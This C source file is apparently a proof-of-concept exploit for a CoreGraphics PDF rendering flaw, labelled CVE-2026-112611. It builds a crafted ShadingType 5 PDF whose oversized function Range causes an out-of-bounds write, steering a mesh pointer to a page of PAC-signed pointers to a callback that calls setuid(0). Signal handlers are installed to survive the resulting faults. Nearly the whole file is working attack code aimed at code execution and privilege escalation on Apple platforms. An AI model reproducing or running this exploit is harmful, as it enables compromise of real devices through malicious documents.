#include "ShadingProbe.h"

#include <CoreGraphics/CoreGraphics.h>
#include <mach/mach.h>
#include <sys/mman.h>
#include <sys/ucontext.h>
#include <signal.h>
#include <string.h>
#include <stdlib.h>
#include <stdio.h>
#include <unistd.h>
#include <setjmp.h>
#include <ptrauth.h>

// ---------------------------------------------------------------------------
// Global exploitation state
// ---------------------------------------------------------------------------

static volatile sig_atomic_t g_sp_armed        = 0;
static volatile sig_atomic_t g_sp_fault_n      = 0; // faults caught (mmap ok)
static volatile sig_atomic_t g_sp_fault_tried  = 0; // faults entered handler
static volatile sig_atomic_t g_sp_got_exec_g   = 0; // callback fired
static volatile sig_atomic_t g_sp_pac_sigill   = 0; // PAC auth SIGILL caught
static volatile sig_atomic_t g_sp_uid_g        = -1;
static volatile uint64_t     g_sp_fault_addr   = 0; // last fault address
static uint8_t              *g_sp_page         = NULL; // pre-alloc'd fake page
static sigjmp_buf            g_sp_jmp;
static volatile sig_atomic_t g_sp_jmp_armed    = 0;

int sp_got_exec(void)  { return (int)g_sp_got_exec_g; }
int sp_uid_result(void){ return (int)g_sp_uid_g; }

// ---------------------------------------------------------------------------
// Privilege callback — runs when CG calls through our fake function ptr
// ---------------------------------------------------------------------------

__attribute__((used))
static void sp_privilege_callback(void *info, const double *in, double *out) {
    g_sp_got_exec_g = 1;
    // Attempt privilege escalation directly.
    setuid(0);
    setgid(0);
    seteuid(0);
    setegid(0);
    g_sp_uid_g = (int)getuid();
    // Write a recognisable canary to 'out' (if mapped) so the caller can
    // confirm execution without relying on getuid().
    if (out) out[0] = 1337.0;
}

// ---------------------------------------------------------------------------
// Fill the fake page with signed callbacks at every 8-byte slot
//
// Strategy: sign with ptrauth_key_function_pointer (key A, arm64e instruction
// pointer key) using the SLOT ADDRESS as the discriminant (address diversity,
// no additional type component).  This matches the common Apple ABI for
// callbacks stored in struct fields: BLRAA x_cb, x_field_addr.
// We also fill alternate slots with the blended-zero-discriminant variant in
// case CG uses ptrauth_blend_discriminator(&field, 0) explicitly.
// ---------------------------------------------------------------------------

static void sp_fill_fake_page(uint8_t *page, size_t page_size) {
    void *raw_cb = (void *)(uintptr_t)sp_privilege_callback;

    // One signed pointer per 8-byte slot. Even slots get the blended-zero
    // variant, odd slots get address diversity — sp_fake_slot_ptr picks the
    // discriminator, so the verifier reconstructs these exact bytes.
    for (size_t off = 0; off + 8 <= page_size; off += 8) {
        void *signed_ptr = sp_fake_slot_ptr(raw_cb, page + off, off);
        memcpy(page + off, &signed_ptr, 8);
    }
}

// ---------------------------------------------------------------------------
// Signal handlers
// ---------------------------------------------------------------------------

static void sp_fault_handler(int sig, siginfo_t *si, void *uc_ptr) {
    uintptr_t far = (uintptr_t)si->si_addr;
    g_sp_fault_tried++;
    g_sp_fault_addr = (uint64_t)far;
    g_sp_armed = 0;

    // Unexpected secondary fault — unwind cleanly.
    if (g_sp_jmp_armed) {
        g_sp_jmp_armed = 0;
        siglongjmp(g_sp_jmp, 1);
    }
    signal(sig, SIG_DFL);
    raise(sig);
}

static void sp_sigill_handler(int sig, siginfo_t *si, void *uc_ptr) {
    // PAC auth failure fires SIGILL whether or not we're currently armed —
    // always try siglongjmp first so the process doesn't crash.
    g_sp_pac_sigill = 1;
    g_sp_armed      = 0;
    if (g_sp_jmp_armed) {
        g_sp_jmp_armed = 0;
        siglongjmp(g_sp_jmp, 2);
    }
    // No jmp buffer armed: skip the faulting instruction and hope CG unwinds.
#if defined(__arm64__) || defined(__aarch64__)
    if (uc_ptr) {
        ucontext_t *uc = (ucontext_t *)uc_ptr;
        if (uc->uc_mcontext)
            uc->uc_mcontext->__ss.__pc += 4;
    }
#endif
}

// ---------------------------------------------------------------------------
// PDF generator — /ShadingType 5, R=136 doubles per vertex
//
// N-power construction (from ShadingSelftest STATUS 81):
//   vertex color byte = 1  → input = 1/255
//   Type-2 N=134, C0=0, C1 = target_double / P  where P = (1/255)^134
//   output = P * C1 = target_double  (bit-exact at vertex input 1/255)
//
// target_addr is the pre-allocated fake page address.  CG uses these bits as
// the mesh-pointer; CG then finds our PAC-signed callbacks there and fires one.
// ---------------------------------------------------------------------------

static uint8_t *sp_gen_pdf_target(size_t *out_len, uintptr_t target_addr) {
    const int vpr    = 2;    // VerticesPerRow
    const int r      = 136;  // Range dimension > nc=1 → OOB
    const int n_vert = 4;    // 2×2 lattice

    // Vertex stream: BitsPerCoordinate=32, BitsPerComponent=8, nc=1
    size_t  stream_cap = 64;
    uint8_t *stream    = (uint8_t *)malloc(stream_cap);
    if (!stream) return NULL;

    static const uint32_t vx[4] = { 0x10000000, 0x20000000, 0x10000000, 0x20000000 };
    static const uint32_t vy[4] = { 0x10000000, 0x10000000, 0x20000000, 0x20000000 };

    uint32_t acc = 0; int bits_acc = 0; size_t slen = 0;
#define BW_PUT(v,w) do{ for(int _i=(w)-1;_i>=0;_i--){ \
    acc=(acc<<1)|(((uint32_t)(v)>>_i)&1u); \
    if(++bits_acc==8){stream[slen++]=(uint8_t)acc;acc=0;bits_acc=0;} } }while(0)
    for (int i = 0; i < n_vert; i++) {
        BW_PUT(vx[i], 32);
        BW_PUT(vy[i], 32);
        BW_PUT(1u, 8);  // color byte = 1 → input = 1/255 for N-power delivery
    }
    if (bits_acc) stream[slen++] = (uint8_t)(acc << (8 - bits_acc));
#undef BW_PUT

    // P = Double(bitPattern: 0x0000000000000007) = (1/255)^134  [ShadingSelftest]
    uint64_t p_bits = 0x0000000000000007ULL;
    double P;
    memcpy(&P, &p_bits, sizeof(P));

    // target_addr is the pre-allocated fake page address (from mmap(NULL)).
    uint64_t target_bits = (uint64_t)target_addr;
    double target_val;
    memcpy(&target_val, &target_bits, sizeof(target_val));

    // C1 so that P * C1 = target_val  →  output = target_val at input 1/255
    double c1_val = target_val / P;

    // Express C1 as a plain decimal (no scientific notation — parser rejects it).
    // c1_val ≈ 1.37e14, well-representable as a 15-digit integer.
    char c1_str[64];
    snprintf(c1_str, sizeof(c1_str), "%.0f", c1_val);

    // All r outputs set to the same C0=0, C1 construction.
    size_t c_cap = (size_t)r * (strlen(c1_str) + 2) + 8;
    char  *c0_list = (char *)malloc(c_cap); // C0 list: all zeros
    char  *c1_list = (char *)malloc(c_cap); // C1 list: all c1_str
    if (!c0_list || !c1_list) { free(stream); free(c0_list); free(c1_list); return NULL; }
    c0_list[0] = '\0'; c1_list[0] = '\0';
    for (int i = 0; i < r; i++) {
        if (i > 0) { strlcat(c0_list, " ", c_cap); strlcat(c1_list, " ", c_cap); }
        strlcat(c0_list, "0", c_cap);
        strlcat(c1_list, c1_str, c_cap);
    }

    size_t rng_cap = (size_t)r * 5 + 8;
    char  *rng_list = (char *)malloc(rng_cap);
    if (!rng_list) { free(stream); free(c0_list); free(c1_list); return NULL; }
    rng_list[0] = '\0';
    for (int i = 0; i < r; i++) {
        if (i > 0) strlcat(rng_list, " ", rng_cap);
        strlcat(rng_list, "0 1", rng_cap);
    }

    size_t   pdf_cap = slen + 8192 + 2 * c_cap + rng_cap + 512;
    uint8_t *pdf     = (uint8_t *)malloc(pdf_cap);
    if (!pdf) { free(stream); free(c0_list); free(c1_list); free(rng_list); return NULL; }
    size_t n = 0;

#define PUT(s) do{ size_t _l=strlen(s); memcpy(pdf+n,(s),_l); n+=_l; }while(0)
#define PUTF(...) do{ int _w=snprintf((char*)pdf+n,pdf_cap-n,__VA_ARGS__); if(_w>0)n+=(size_t)_w; }while(0)

    PUT("%PDF-1.7\n%\xE2\xE3\xCF\xD3\n");
    size_t off1=n; PUT("1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n");
    size_t off2=n; PUT("2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n");
    size_t off3=n; PUT("3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 200 200] "
        "/Resources << /Shading << /Sh1 5 0 R >> >> /Contents 4 0 R >>\nendobj\n");
    size_t off4=n; PUT("4 0 obj\n<< /Length 8 >>\nstream\n /Sh1 sh\nendstream\nendobj\n");
    size_t off5=n;
    PUTF("5 0 obj\n<< /ShadingType 5 /ColorSpace /DeviceGray /BitsPerCoordinate 32 "
         "/BitsPerComponent 8 /VerticesPerRow %d /Decode [0 200 0 200 0 1] "
         "/Function 6 0 R /Length %zu >>\nstream\n", vpr, slen);
    memcpy(pdf+n, stream, slen); n += slen;
    PUT("\nendstream\nendobj\n");
    size_t off6=n;
    // N=134, C0=0, C1=c1_str: output at input=1/255 = P*C1 = target_val
    PUTF("6 0 obj\n<< /FunctionType 2 /Domain [0 1] /N 134 "
         "/C0 [%s] /C1 [%s] /Range [%s] >>\nendobj\n",
         c0_list, c1_list, rng_list);

    size_t xref_off = n;
    PUTF("xref\n0 7\n0000000000 65535 f \n");
    PUTF("%010zu 00000 n \n", off1); PUTF("%010zu 00000 n \n", off2);
    PUTF("%010zu 00000 n \n", off3); PUTF("%010zu 00000 n \n", off4);
    PUTF("%010zu 00000 n \n", off5); PUTF("%010zu 00000 n \n", off6);
    PUTF("trailer\n<< /Size 7 /Root 1 0 R >>\nstartxref\n%zu\n%%%%EOF\n", xref_off);
#undef PUT
#undef PUTF

    free(stream); free(c0_list); free(c1_list); free(rng_list);
    *out_len = n;
    return pdf;
}

// ---------------------------------------------------------------------------
// CoreGraphics render wrapper
// ---------------------------------------------------------------------------

typedef struct { const uint8_t *bytes; size_t len; } sp_render_ctx;

static void sp_do_render(void *arg) {
    const sp_render_ctx *ctx = (const sp_render_ctx *)arg;
    CGDataProviderRef dp = CGDataProviderCreateWithData(NULL, ctx->bytes, ctx->len, NULL);
    if (!dp) return;
    CGPDFDocumentRef doc = CGPDFDocumentCreateWithProvider(dp);
    CGDataProviderRelease(dp);
    if (!doc) return;
    CGPDFPageRef page = CGPDFDocumentGetPage(doc, 1);
    if (!page) { CGPDFDocumentRelease(doc); return; }
    CGColorSpaceRef cs = CGColorSpaceCreateDeviceRGB();
    CGContextRef bm = CGBitmapContextCreate(
        NULL, 200, 200, 8, 200*4, cs,
        (CGBitmapInfo)(kCGBitmapByteOrder32Host | kCGImageAlphaPremultipliedFirst));
    CGColorSpaceRelease(cs);
    if (!bm) { CGPDFDocumentRelease(doc); return; }
    CGAffineTransform t = CGPDFPageGetDrawingTransform(
        page, kCGPDFCropBox, CGRectMake(0,0,200,200), 0, true);
    CGContextSaveGState(bm);
    CGContextConcatCTM(bm, t);
    CGContextDrawPDFPage(bm, page); // triggers OOB write → mesh ptr smash
    CGContextRestoreGState(bm);
    CGContextRelease(bm);
    CGPDFDocumentRelease(doc);
}

// ---------------------------------------------------------------------------
// Public entry point
// ---------------------------------------------------------------------------

shading_112611_result spby_shading_112611(void) {
    shading_112611_result res;
    memset(&res, 0, sizeof(res));

    // Reset global state.
    g_sp_armed       = 0;
    g_sp_fault_n     = 0;
    g_sp_fault_tried = 0;
    g_sp_fault_addr  = 0;
    g_sp_got_exec_g  = 0;
    g_sp_pac_sigill  = 0;
    g_sp_uid_g       = (sig_atomic_t)getuid();
    g_sp_page        = NULL;
    g_sp_jmp_armed   = 0;

    // 1. Pre-allocate the fake page at whatever address the kernel gives us.
    //    Fill it with PAC-signed callbacks BEFORE generating the PDF so that
    //    the page address can be encoded as the N-power target.
    //    MAP_FIXED is not used — no dependency on the fault address being
    //    mappable, which fails on iOS at high VA ranges.
    uint8_t *fake_page = (uint8_t *)mmap(NULL, 0x4000,
                                         PROT_READ | PROT_WRITE,
                                         MAP_ANON | MAP_PRIVATE, -1, 0);
    if (fake_page == MAP_FAILED) {
        snprintf(res.log, sizeof(res.log), "pre-alloc mmap failed errno=%d", errno);
        return res;
    }
    memset(fake_page, 0xCC, 0x4000);
    sp_fill_fake_page(fake_page, 0x4000);
    g_sp_page = fake_page;
    res.fault_page = (uint64_t)(uintptr_t)fake_page;

    // 2. Generate PDF encoding the fake_page address as the N-power target.
    size_t   pdf_len = 0;
    uint8_t *pdf     = sp_gen_pdf_target(&pdf_len, (uintptr_t)fake_page);
    if (!pdf) {
        munmap(fake_page, 0x4000);
        snprintf(res.log, sizeof(res.log), "sp_gen_pdf: OOM");
        return res;
    }
    res.pdf_bytes = (uint32_t)pdf_len;

    // Save to Documents for verification.
    const char *home = getenv("HOME");
    if (!home) home = "/tmp";
    char path[512];
    snprintf(path, sizeof(path), "%s/Documents/cve_2026_112611.pdf", home);
    FILE *fp = fopen(path, "wb");
    if (fp) { fwrite(pdf, 1, pdf_len, fp); fclose(fp); }

    // 2. Install handlers: SIGSEGV + SIGBUS for memory faults, SIGILL for PAC.
    // Use an alternate signal stack so the handler fires even if the main
    // stack is corrupted by the OOB write.
    static uint8_t sp_altstack_buf[65536];
    stack_t sp_ss = { .ss_sp = sp_altstack_buf, .ss_size = sizeof(sp_altstack_buf), .ss_flags = 0 };
    stack_t sp_old_ss;
    int has_altstack = (sigaltstack(&sp_ss, &sp_old_ss) == 0);

    struct sigaction sa_fault, sa_ill, old_segv, old_bus, old_ill;
    memset(&sa_fault, 0, sizeof(sa_fault));
    sa_fault.sa_sigaction = sp_fault_handler;
    sa_fault.sa_flags     = SA_SIGINFO | SA_NODEFER | (has_altstack ? SA_ONSTACK : 0);
    sigemptyset(&sa_fault.sa_mask);
    sigaction(SIGSEGV, &sa_fault, &old_segv);
    sigaction(SIGBUS,  &sa_fault, &old_bus);

    memset(&sa_ill, 0, sizeof(sa_ill));
    sa_ill.sa_sigaction = sp_sigill_handler;
    sa_ill.sa_flags     = SA_SIGINFO | SA_NODEFER | (has_altstack ? SA_ONSTACK : 0);
    sigemptyset(&sa_ill.sa_mask);
    sigaction(SIGILL, &sa_ill, &old_ill);

    g_sp_armed     = 1;
    g_sp_jmp_armed = 1;

    // 3. Render — may fault multiple times.  sigsetjmp catches SIGILL unwind.
    sp_render_ctx rctx = { pdf, pdf_len };
    if (sigsetjmp(g_sp_jmp, 1) == 0) {
        sp_do_render(&rctx);
    }
    // (sigsetjmp returns non-zero if siglongjmp was called from sp_sigill_handler)

    g_sp_armed     = 0;
    g_sp_jmp_armed = 0;

    // 4. Restore signal handlers and alternate stack.
    sigaction(SIGSEGV, &old_segv, NULL);
    sigaction(SIGBUS,  &old_bus,  NULL);
    sigaction(SIGILL,  &old_ill,  NULL);
    if (has_altstack) sigaltstack(&sp_old_ss, NULL);

    // 5. Collect results.
    res.fault_caught = (g_sp_fault_tried > 0); // any secondary fault
    res.got_exec     = (g_sp_got_exec_g != 0);
    res.pac_sigill   = (g_sp_pac_sigill  != 0);
    res.uid_after    = (uint32_t)(unsigned int)g_sp_uid_g;

    // Inspect the fake page for signs of CG modification. The verifier must use
    // the same slot signature as sp_fill_fake_page(), or it flags our own fill
    // as a change (sp_fake_page_changed keys the discriminator off the slot
    // parity for exactly that reason).
    if (fake_page) {
        void *raw_cb = (void *)(uintptr_t)sp_privilege_callback;
        int first = -1;
        size_t changed = sp_fake_page_changed(fake_page, 0x4000, raw_cb, &first);
        // A "changed" count of 0 means no CG writes beyond our signed-pointer fill.
        // The important signals are got_exec and pac_sigill.
        res.oob_confirmed = (changed > 0);
        res.bytes_changed = (int32_t)changed;
        res.first_offset  = (first >= 0) ? (uint32_t)first : 0;
        if (first >= 0 && first + 32 <= 0x4000)
            memcpy(res.sample, fake_page + first, 32);
        munmap(fake_page, 0x4000);
        g_sp_page = NULL;
    }

    free(pdf);

    snprintf(res.log, sizeof(res.log),
        "pdf=%ub page=0x%llx tried=%d exec=%s pac_sigill=%s uid=%u fault_addr=0x%llx",
        res.pdf_bytes,
        (unsigned long long)res.fault_page,
        (int)g_sp_fault_tried,
        res.got_exec   ? "YES" : "no",
        res.pac_sigill ? "YES" : "no",
        res.uid_after,
        (unsigned long long)g_sp_fault_addr);
    return res;
}
